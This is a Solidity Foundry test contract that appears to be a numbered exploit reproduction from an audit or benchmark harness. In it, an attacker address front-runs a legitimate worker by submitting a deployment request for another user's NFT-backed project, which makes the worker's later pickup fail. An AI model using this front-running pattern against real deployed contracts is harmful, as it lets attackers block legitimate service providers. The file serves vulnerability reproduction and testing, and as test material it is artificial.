// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_446_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address user = address(0xB0B);
        address legitWorker = address(0xC0FFEE);
        address attacker = address(0xBAD);

        _attacker(attacker);

        nft.mint(user, 1);
        nft.mint(user, 2);

        bytes32 projectA = bytes32(uint256(0xA1));
        bytes32 projectB = bytes32(uint256(0xB2));

        vm.startPrank(user);
        bytes32 reqA = blueprint.createAgentWithNFT(projectA, "proposalA", address(0), "server", 1);
        bytes32 reqB = blueprint.createAgentWithNFT(projectB, "proposalB", address(0), "server", 2);
        vm.stopPrank();

        bytes memory dataA = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA);
        vm.startPrank(legitWorker);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        vm.startPrank(attacker);
        blueprint.submitDeploymentRequest(projectB, reqB);
        vm.stopPrank();

        bytes memory dataB = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB);
        vm.startPrank(legitWorker);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        vm.stopPrank();
        assertFalse(okAfter, "after probe should fail");
    }
}
